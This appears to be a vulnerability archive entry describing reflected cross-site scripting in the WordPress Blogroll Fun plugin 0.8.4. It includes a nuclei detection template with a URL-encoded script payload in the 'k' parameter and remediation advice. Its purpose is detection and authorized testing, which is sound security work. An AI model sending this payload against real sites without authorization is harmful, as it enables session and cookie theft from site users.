---
title: 'wp-blogroll-fun-xss: WordPress Blogroll Fun-Show Last Post and Last Update Time 0.8.4 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Blogroll Fun Show Last Post and Last Update Time
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-blogroll-fun-xss.yaml
biupoc_url: https://poc.biu.life/ti/pEcPjpFROr7jfUSgAJHdiDzmfCyDTQxIT2kDrg8qtmAtBjJtUY6Y7VVUO0znP5pqWwG12z1LZMipGcb3wBsi-ze3vyOkcGuxNbO_fS6dP_CzK9cMWuPaWBBG2HIQ0tBp5ZrkNJrS5BLBPRw04DQjnFVtOaC-WCM
references:
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-blogroll-fun-show-last-post-and-last-update-time-cross-site-scripting-0-8-4
- https://s4e.io/tools/wordpress-blogroll-fun-show-last-post-and-last-update-time-cross-site-scripting
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blogroll-fun/blogroll-fun-show-last-post-and-last-update-time-085-reflected-cross-site-scripting
- https://codevigilant.com/disclosure/wp-plugin-blogroll-fun-a3-cross-site-scripting-xss/
- https://seguridadwp.es/vulnerabilidades-wp/2014/07/blogroll-fun-xss-0-8-5-41530ab6
- https://www.acunetix.com/vulnerabilities/web/tag/xss/severity/high/
---

# wp-blogroll-fun-xss: WordPress Blogroll Fun-Show Last Post and Last Update Time 0.8.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pEcPjpFROr7jfUSgAJHdiDzmfCyDTQxIT2kDrg8qtmAtBjJtUY6Y7VVUO0znP5pqWwG12z1LZMipGcb3wBsi-ze3vyOkcGuxNbO_fS6dP_CzK9cMWuPaWBBG2HIQ0tBp5ZrkNJrS5BLBPRw04DQjnFVtOaC-WCM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Blogroll Fun Show Last Post and Last Update Time
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Plugin Blogroll Fun-Show Last Post and Last Update Time 0.8.4 and possibly prior versions are prone to a cross-site scripting vulnerability because of a failure to properly sanitize user-supplied input. An attacker may leverage this issue to execute arbitrary script code in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-blogroll-fun-xss

info:
  name: WordPress Blogroll Fun-Show Last Post and Last Update Time 0.8.4 - Cross-Site Scripting
  author: DhiyaneshDK
  severity: high
  description: |
    WordPress Plugin Blogroll Fun-Show Last Post and Last Update Time 0.8.4 and possibly prior versions are prone to a cross-site scripting vulnerability because of a failure to properly sanitize user-supplied input. An attacker may leverage this issue to execute arbitrary script code in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  remediation: Update to plugin version 0.8.5 or later.
  reference:
    - https://codevigilant.com/disclosure/wp-plugin-blogroll-fun-a3-cross-site-scripting-xss/
    - https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-blogroll-fun-show-last-post-and-last-update-time-cross-site-scripting-0-8-4/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
  tags: wordpress,wp-plugin,xss,unauth,wp,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/blogroll-fun/blogroll.php?k=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Got: <script>alert(document.domain)</script><br>'

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100bfb5c67ed51fe5d8b18415e24a774f8da1076b6cfb74c12d6e331e40e571a8f00220624351cc5e581946026337bfca2ab95db8c66bd2da7cff115c38295dfe2bb905:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-blogroll-fun-xss-wordpress-blogroll-fun-show-last-post-and-last-update-time-0-8-4-cross.yaml`](../../pocs/2025/2025_wp-blogroll-fun-xss-wordpress-blogroll-fun-show-last-post-and-last-update-time-0-8-4-cross.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-blogroll-fun-xss.yaml
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-blogroll-fun-show-last-post-and-last-update-time-cross-site-scripting-0-8-4
- https://s4e.io/tools/wordpress-blogroll-fun-show-last-post-and-last-update-time-cross-site-scripting
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/blogroll-fun/blogroll-fun-show-last-post-and-last-update-time-085-reflected-cross-site-scripting
- https://codevigilant.com/disclosure/wp-plugin-blogroll-fun-a3-cross-site-scripting-xss/
- https://seguridadwp.es/vulnerabilidades-wp/2014/07/blogroll-fun-xss-0-8-5-41530ab6
- https://www.acunetix.com/vulnerabilities/web/tag/xss/severity/high/
